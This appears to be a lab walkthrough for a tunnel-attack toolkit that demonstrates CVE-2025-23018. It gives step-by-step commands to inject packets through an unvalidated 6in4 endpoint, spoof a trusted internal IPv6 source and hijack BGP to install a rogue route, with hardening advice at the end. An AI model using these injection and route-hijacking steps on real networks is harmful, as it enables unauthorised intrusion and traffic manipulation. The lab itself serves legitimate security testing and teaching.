# 6in4 / SIT tunnel-injection walkthrough

Prove that a 6in4 tunnel endpoint decapsulates **unvalidated** 6in4 (proto 41) and
routes the inner **IPv6** packet into the network behind it (CVE-2025-23018, the
IPv6-inner member of CERT/CC VU#199397), from a host that is **not** the tunnel
peer. This is the IPv6-inner sibling of the IP-in-IP lab — the same
decapsulate-and-route flaw, with an inner IPv6 packet and ICMPv6.

## Topology

```
  site A behind r1                           site B behind r2 (victim)
   hostA 2001:db8:10::11                       hostB 2001:db8:20::11
      |                                            |
     r1 (FRR) --- underlay 172.31.31.0/24 ----- r2 (FRR)
      |        dual-stack 2001:db8:31::/64          |
      |     6in4 tun0 2001:db8:ff::1 <-> ::2         |
      |            OSPFv3 over the tunnel            |
      +------------------- sw (L2) ------------------+
                            |
         attacker 172.31.31.66 / 2001:db8:31::66  (underlay, not the peer)
```

`r1` and `r2` are a legitimate site-to-site pair: a 6in4 tunnel (`tun0`) carrying
IPv6 over the `172.31.31.0/24` underlay, OSPFv3 riding the tunnel so the two IPv6
sites reach each other. The underlay is **dual-stack** — a 6in4 attacker needs an
IPv6 source the interior can route a reply back to, exactly what a real 6in4 broker
already provides. The attacker sits on the underlay but is **not** `r1`.

The vulnerability is on `r2`: like the devices in CVE-2025-23018 it has the
catch-all `sit0` fallback up and IPv6 forwarding on, so it decapsulates 6in4 from
**any** source (not just its peer `r1`) and routes the inner IPv6 packet onward.

## Run it

```bash
docker build -t routopsy -f ../../../routopsy-toolkit/Dockerfile ../../../routopsy-toolkit
./deploy.sh          # loads the host sit module, deploys the lab
```

Baseline — the legitimate tunnel works:

```bash
sudo docker exec clab-routopsysit-r1 vtysh -c 'show ipv6 ospf6 neighbor'   # 2.2.2.2 Full
sudo docker exec clab-routopsysit-hostA ping6 -c2 2001:db8:20::11          # A -> B over the tunnel
```

## Scan — does r2 decapsulate unvalidated 6in4?

```bash
sudo docker exec clab-routopsysit-attacker \
  routopsy --sit-scan 172.31.31.2 --interface eth1 --sit-overlay 2001:db8:20::/64 --scan-timeout 3
```

The attacker wraps an ICMPv6 echo in an outer IPv4 header (proto 41) to `r2`, with
the **inner IPv6 source set to its own address** (`2001:db8:31::66`) and the inner
destination a host in site B. If `r2` decapsulates and routes, the echo reply comes
back to the attacker **un-encapsulated** — the proof:

```
[+]172.31.31.2 decapsulated our 6in4 - 2001:db8:20::1 replied

[+]172.31.31.2 decapsulates unvalidated 6in4 (CVE-2025-23018):
    inner target 2001:db8:20::1 -> 2001:db8:20::1 answered
    => you can inject inner IPv6 packets into the network behind 172.31.31.2.
```

`--sit-overlay` probes the first host (`::1`) of the IPv6 subnet behind the
endpoint. You can instead point `--sit-inner-target` at a single internal IPv6.

## Inject into the far network (`--sit-inject`)

Because `r2` decapsulates from a non-peer source, the attacker can inject any inner
IPv6 packet into site B. With your own address as the inner source it round-trips —
a live foothold you can confirm with `--sit-listen`:

```bash
sudo docker exec clab-routopsysit-attacker \
  routopsy --sit-inject 172.31.31.2 --interface eth1 \
           --sit-inner-target 2001:db8:20::11 --sit-count 3 --sit-listen 3
# [+]Live foothold: 2001:db8:20::11 replied (3 reply/replies) -> 172.31.31.2
#    decapsulates and routes your traffic inward.
```

With `--sit-spoof-src` you forge a **trusted internal** IPv6 source — the packet
appears inside site B to originate from a host the segment trusts (one-way; replies
route to the forged address, not to you):

```bash
# Watch inside site B:
sudo docker exec clab-routopsysit-hostB tcpdump -ni eth1 icmp6 &

sudo docker exec clab-routopsysit-attacker \
  routopsy --sit-inject 172.31.31.2 --interface eth1 \
           --sit-inner-target 2001:db8:20::11 --sit-spoof-src 2001:db8:10::11
```

hostB — inside a segment the attacker cannot route to — logs
`2001:db8:10::11 > 2001:db8:20::11: ICMP6 echo request`. Segmentation crossed with a
crafted frame, sourced from a spoofed internal IPv6.

## Routing follow-through (`--sit-connect`)

`inject` is scapy firing one-off packets. To let routopsy's **routing engine** act
through the endpoint, `--sit-connect` gives the OS a real kernel 6in4 tunnel to it
and routes an internal IPv6 target through that interface. In this lab `r2` also
speaks **BGP on its internal IPv6 side** (`2001:db8:20::1`, AS 65002) — a routing
plane the attacker can reach *only* through the decap.

```bash
# Bring up a kernel 6in4 tunnel to r2 and route its internal BGP IPv6 through it:
sudo docker exec clab-routopsysit-attacker \
  routopsy --sit-connect 172.31.31.2 --interface eth1 --sit-route 2001:db8:20::1/128
# [+]ropsit0 is up routing 2001:db8:20::1/128
```

Now peer **IPv6 BGP** over it (AS 65066), injecting `2001:db8:66::/64`. The session's
packets to `2001:db8:20::1` go 6in4→r2 (decapsulated inward); r2's replies return to
your **underlay IPv6** un-encapsulated — which **TCP tolerates** (it matches on the
4-tuple, not the arrival interface). The inner route's source is pinned to your
underlay IPv6 (`2001:db8:31::66`) so those replies have somewhere to land. `r2`
installs the injected route:

```bash
sudo docker exec clab-routopsysit-r2 vtysh -c 'show ipv6 route 2001:db8:66::/64'
#   Known via "bgp", distance 20, ... Status: Installed
#   * 2001:db8:31::66, via eth1   (next-hop = the attacker's underlay IPv6)
```

Tear the tunnel down with:

```bash
sudo docker exec clab-routopsysit-attacker routopsy --sit-connect 172.31.31.2 --sit-disconnect
```

> **Why BGP, not OSPFv3.** The endpoint has no tunnel back to the attacker, so
> replies return un-encapsulated off the tunnel netdev. TCP-based BGP copes with
> that; OSPFv3's interface-bound multicast adjacency does not form across the
> asymmetric path — the same "BGP yes, OSPF no" outcome as the GRE and IP-in-IP
> tracks.

```bash
./destroy.sh
```

## Preconditions (why a real endpoint may resist)

- You need IPv4 reachability to the endpoint's 6in4 address, **and** an IPv6 source
  the interior can route a reply back to (a dual-stack underlay or a broker-assigned
  prefix — otherwise the round-trip scan sees nothing, though one-way inject still
  lands).
- The endpoint must decapsulate without validating the tunnel source — the
  CVE-2025-23018 behaviour. A strict point-to-point tunnel bound to a specific
  `remote` peer rejects a third-party source; the permissive/fallback `sit0`
  configuration does not.

## Hardening

- Bind 6in4 tunnels to a specific peer and **drop proto 41 from any other source**
  (per-tunnel source checks; disable the catch-all `sit0` fallback — `ip link set
  sit0 down`, or don't load the `sit` module).
- Filter IP protocol 41 at the perimeter to only the known tunnel peers.
- Prefer authenticated/encrypted tunnels (IPsec) over bare 6in4.
- Protect the internal IPv6 routing plane with protocol authentication.

> Only probe and inject into endpoints you are authorised to test.
